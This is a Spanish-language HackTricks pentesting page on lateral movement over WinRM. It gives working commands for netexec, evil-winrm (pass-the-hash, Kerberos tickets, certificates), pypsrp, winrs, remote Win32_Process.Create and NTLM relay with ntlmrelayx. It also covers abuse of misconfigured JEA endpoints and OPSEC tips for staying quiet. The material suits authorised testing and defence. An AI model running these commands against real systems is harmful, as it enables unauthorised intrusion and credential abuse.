# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRM es uno de los transportes de **movimiento lateral** más prácticos en entornos Windows porque proporciona un shell remoto a través de **WS-Man/HTTP(S)** sin necesidad de trucos para crear servicios SMB. Si el destino expone **5985/5986** y tu principal tiene permiso para usar la administración remota, a menudo puedes pasar de «credenciales válidas» a «shell interactivo» muy rápidamente.

Para la **enumeración de protocolos/servicios**, los agentes de escucha, la habilitación de WinRM, `Invoke-Command` y el uso general de clientes, consulta:

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>Por qué los operadores prefieren WinRM

- Usa **HTTP/HTTPS** en lugar de SMB/RPC, por lo que a menudo funciona donde se bloquea la ejecución al estilo PsExec.
- Con **Kerberos**, evita enviar credenciales reutilizables al destino.
- Funciona sin problemas con herramientas de **Windows**, **Linux** y **Python** (`winrs`, `evil-winrm`, `pypsrp`, `netexec`).
- La ruta de administración remota interactiva de PowerShell inicia **`wsmprovhost.exe`** en el destino en el contexto del usuario autenticado, lo que desde el punto de vista operativo es distinto de la ejecución basada en servicios.

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>Modelo de acceso y requisitos previos

En la práctica, el movimiento lateral exitoso mediante WinRM depende de **tres** cosas:

1. El destino tiene un **agente de escucha de WinRM** (`5985`/`5986`) y reglas de firewall que permiten el acceso.
2. La cuenta puede **autenticarse** en el endpoint.
3. La cuenta tiene permiso para **abrir una sesión de administración remota**.

Formas habituales de obtener ese acceso:

- **Administrador local** en el destino.
- Pertenencia a **Usuarios de administración remota** en sistemas más recientes o a **WinRMRemoteWMIUsers__** en sistemas/componentes que aún reconocen ese grupo.
- Derechos explícitos de administración remota delegados mediante descriptores de seguridad locales o cambios en las ACL de la administración remota de PowerShell.

Si ya tienes control de un equipo con derechos de administrador, recuerda que también puedes **delegar el acceso a WinRM sin pertenecer al grupo de administradores** mediante las técnicas descritas aquí:

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>Detalles de autenticación importantes para el movimiento lateral

- **Kerberos requiere un nombre de host/FQDN**. Si te conectas mediante una dirección IP, el cliente suele recurrir a **NTLM/Negotiate**.
- En casos límite de **grupos de trabajo** o de relaciones de confianza cruzadas, NTLM suele requerir **HTTPS** o que el destino se añada a **TrustedHosts** en el cliente.
- Con **cuentas locales** mediante Negotiate en un grupo de trabajo, las restricciones de acceso remoto de UAC pueden impedir el acceso, a menos que se use la cuenta de administrador integrada o `LocalAccountTokenFilterPolicy=1`.
- La administración remota de PowerShell usa de forma predeterminada el **`HTTP/<host>` SPN**. En entornos donde `HTTP/<host>` ya está registrado para otra cuenta de servicio, Kerberos de WinRM puede fallar con `0x80090322`; usa un SPN que incluya el puerto o cambia a **`WSMAN/<host>`** si ese SPN existe.<sup>[[3]](#references)</sup>

Si consigues credenciales válidas mediante un ataque de pulverización de contraseñas, validarlas por WinRM suele ser la forma más rápida de comprobar si permiten obtener un shell:

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>Movimiento lateral de Linux a Windows

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>NetExec / CrackMapExec para validación y ejecución de un solo comando

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>Evil-WinRM para shells interactivos

`evil-winrm` sigue siendo la opción interactiva más práctica desde Linux porque admite **contraseñas**, **hashes NT**, **tickets de Kerberos**, **certificados de cliente**, transferencia de archivos y carga de PowerShell/.NET en memoria.

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Caso límite de SPN de Kerberos: `HTTP` frente a `WSMAN`

Cuando el SPN **`HTTP/<host>`** predeterminado provoca errores de Kerberos, prueba a solicitar o usar un ticket **`WSMAN/<host>`** . Esto puede ocurrir en entornos empresariales reforzados o atípicos, donde `HTTP/<host>` ya está asociado a otra cuenta de servicio.<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

Esto también resulta útil después de abusar de **RBCD / S4U** , cuando has forjado o solicitado específicamente un ticket de servicio **WSMAN** en lugar de un ticket `HTTP` genérico.

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>Autenticación basada en certificados

WinRM también admite la **autenticación con certificado de cliente**, pero el certificado debe estar asignado a una **cuenta local** en el destino. Desde una perspectiva ofensiva, esto es relevante cuando:

- has robado o exportado un certificado de cliente válido y una clave privada ya asignados para WinRM;
- has abusado de **AD CS / Pass-the-Certificate** para obtener un certificado para una entidad principal y luego pivotar a otra vía de autenticación;
- operas en entornos que evitan deliberadamente la administración remota basada en contraseñas.

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

La autenticación de WinRM con certificado de cliente es mucho menos común que la autenticación con contraseña, hash o Kerberos, pero, cuando existe, puede ofrecer una vía de **movimiento lateral sin contraseña** que sigue funcionando tras cambiar la contraseña.

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>Python y automatización con `pypsrp`

Si necesitas automatización en lugar de un shell para operadores, `pypsrp` te permite usar WinRM/PSRP desde Python y admite **NTLM**, **autenticación con certificado**, **Kerberos** y **CredSSP** .<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


Si necesitas un control más preciso que el que ofrece el contenedor de alto nivel `Client`, las API de nivel inferior `WSMan` + `RunspacePool` son útiles para dos problemas habituales de los operadores:

- forzar **`WSMAN`** como servicio/SPN de Kerberos en lugar de la expectativa predeterminada de `HTTP` que usan muchos clientes de PowerShell;
- conectarse a un **punto de conexión PSRP no predeterminado** , como una configuración de sesión **JEA** o personalizada, en lugar de `Microsoft.PowerShell`.

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>Los puntos de conexión PSRP personalizados y JEA son importantes durante el movimiento lateral

Una autenticación WinRM correcta **no** siempre implica que accedas al punto de conexión predeterminado y sin restricciones `Microsoft.PowerShell`. Los entornos maduros pueden exponer **configuraciones de sesión personalizadas** o puntos de conexión **JEA** con sus propias ACL y comportamientos de ejecución como otra cuenta.<sup>[[1]](#references)</sup>

Si ya tienes ejecución de código en un host Windows y quieres saber qué superficies de acceso remoto existen, enumera los puntos de conexión registrados:

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

Si existe un punto de conexión útil, especifícalo como destino en lugar de usar el shell predeterminado:

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

Implicaciones prácticas desde el punto de vista ofensivo:

- Un punto de conexión **restringido** aún puede bastar para el movimiento lateral si expone los cmdlets o las funciones adecuados para controlar servicios, acceder a archivos, crear procesos o ejecutar comandos externos o .NET arbitrarios.
- Un rol de **JEA mal configurado** es especialmente valioso cuando expone comandos peligrosos como `Start-Process`, comodines amplios, proveedores con permisos de escritura o funciones proxy personalizadas que permiten eludir las restricciones previstas.
- Los puntos de conexión respaldados por **cuentas virtuales RunAs** o **gMSA** cambian el contexto de seguridad efectivo de los comandos que se ejecutan. En particular, un punto de conexión respaldado por una gMSA puede proporcionar **identidad de red en el segundo salto** , incluso cuando una sesión normal de WinRM se topa con el clásico problema de delegación.

En un punto de conexión personalizado restringido, inspeccione por separado los permisos efectivos sobre comandos y scripts: una lista breve de `Get-Command` por sí sola no demuestra que no se pueda ejecutar un `.ps1` existente. Las [capacidades de rol de JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) controlan explícitamente qué rutas de scripts se pueden invocar; otros puntos de conexión personalizados pueden aplicar reglas de sesión diferentes. Si un script permitido usa un `SecureString` almacenado para crear credenciales para otro host, un blob creado sin una clave explícita usa [Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) y, por lo general, requiere el contexto del usuario y del equipo que lo protegieron para descifrarlo. Revise la ACL del script, los permisos de invocación, la identidad de ejecución y los derechos de las credenciales en sistemas posteriores antes de considerar el código fuente modificable o un blob copiado como una vía de escalada entre hosts. No muestre el valor protegido durante la enumeración pasiva.

Para una función personalizada de JEA que acepte una ruta de archivo, revise conjuntamente la ACL del punto de conexión registrado, la capacidad de rol asignada y la identidad efectiva de ejecución. Es posible que quien realiza la llamada tenga `NoLanguage` mientras que el cuerpo de la función se ejecuta en el modo de lenguaje predeterminado del sistema; además, una cuenta virtual puede tener privilegios de administrador local. Si la función comprueba un directorio permitido mediante un prefijo de cadena sin procesar y luego lee la ruta proporcionada, los componentes `..` pueden resolverse fuera de ese directorio. El límite lo determina la ruta resuelta bajo la identidad de la función, no el modo de lenguaje de quien realiza la llamada ni el prefijo aparente. Confirme cuál es la función accesible y cómo valida la ruta final antes de considerar que poder leer un archivo `.psrc` o `.pssc` constituye un hallazgo de lectura privilegiada de archivos. Consulte las directrices de Microsoft sobre [capacidades de rol de JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) y [consideraciones de seguridad](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations).

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Movimiento lateral nativo de Windows mediante WinRM

### `winrs.exe`

`winrs.exe` viene integrado y resulta útil si desea **ejecutar comandos de forma nativa mediante WinRM** sin abrir una sesión interactiva de comunicación remota de PowerShell:

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

Es fácil olvidar dos opciones que, en la práctica, son importantes:

- A menudo se requiere `/noprofile` cuando la entidad remota **no** es administrador local.
- `/allowdelegate` permite que el shell remoto use sus credenciales con un **tercer host** (por ejemplo, cuando el comando necesita `\\fileserver\share`).

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

En la práctica, `winrs.exe` suele dar lugar a una cadena de procesos remotos similar a:

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

Conviene recordarlo, ya que difiere de la ejecución basada en servicios y de las sesiones interactivas de PSRP.

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>`winrm.cmd` / COM de WS-Man en lugar de comunicación remota de PowerShell

También se puede ejecutar mediante el **transporte WinRM** sin `Enter-PSSession`, invocando clases WMI a través de WS-Man. El transporte sigue siendo WinRM, mientras que el mecanismo de ejecución remota pasa a ser **WMI `Win32_Process.Create`**:

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

Ese enfoque es útil cuando:

- La supervisión del registro de PowerShell es intensa.
- Quieres **transporte WinRM** , pero no un flujo de trabajo clásico de PS Remoting.
- Estás creando o usando herramientas personalizadas en torno al objeto COM **`WSMan.Automation`** .

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>Retransmisión NTLM a WinRM (WS-Man)

Cuando la firma bloquea la retransmisión SMB y las restricciones limitan la retransmisión LDAP, **WS-Man/WinRM** todavía puede ser un objetivo de retransmisión atractivo. Las versiones modernas de `ntlmrelayx.py` incluyen **servidores de retransmisión WinRM** y pueden retransmitir a destinos **`wsman://`** o **`winrms://`** .

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

Dos notas prácticas:

- La retransmisión resulta más útil cuando el destino acepta **NTLM** y se permite que la entidad principal retransmitida use WinRM.
- El código reciente de Impacket gestiona específicamente las solicitudes **`WSMANIDENTIFY: unauthenticated`** para que las pruebas del tipo `Test-WSMan` no interrumpan el flujo de retransmisión.

Para las restricciones de varios saltos después de establecer una primera sesión de WinRM, consulta:

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>Notas sobre OPSEC y detección

- El **remoting interactivo de PowerShell** suele crear **`wsmprovhost.exe`** en el destino.
- **`winrs.exe`** suele crear **`winrshost.exe`** y, después, el proceso secundario solicitado.
- Los puntos de conexión **JEA** personalizados pueden ejecutar acciones como cuentas virtuales **`WinRM_VA_*`** o como una **gMSA** configurada, lo que modifica tanto la telemetría como el comportamiento del segundo salto en comparación con un shell en el contexto de un usuario normal.<sup>[[1]](#references)</sup>
- Si usas PSRP en lugar de `cmd.exe` sin procesar, espera telemetría de **inicio de sesión de red** , eventos del servicio WinRM y registros operativos/de bloques de script de PowerShell.
- Si solo necesitas ejecutar un comando, `winrs.exe` o una ejecución puntual de WinRM pueden ser más discretos que una sesión interactiva de remoting de larga duración.
- Si Kerberos está disponible, prefiere **FQDN + Kerberos** en lugar de IP + NTLM para reducir tanto los problemas de confianza como los incómodos cambios de `TrustedHosts` en el cliente.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Microsoft: consideraciones de seguridad de JEA](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [Léame de pypsrp](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: error `0x80090322` al conectar PowerShell a un servidor remoto mediante WinRM](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
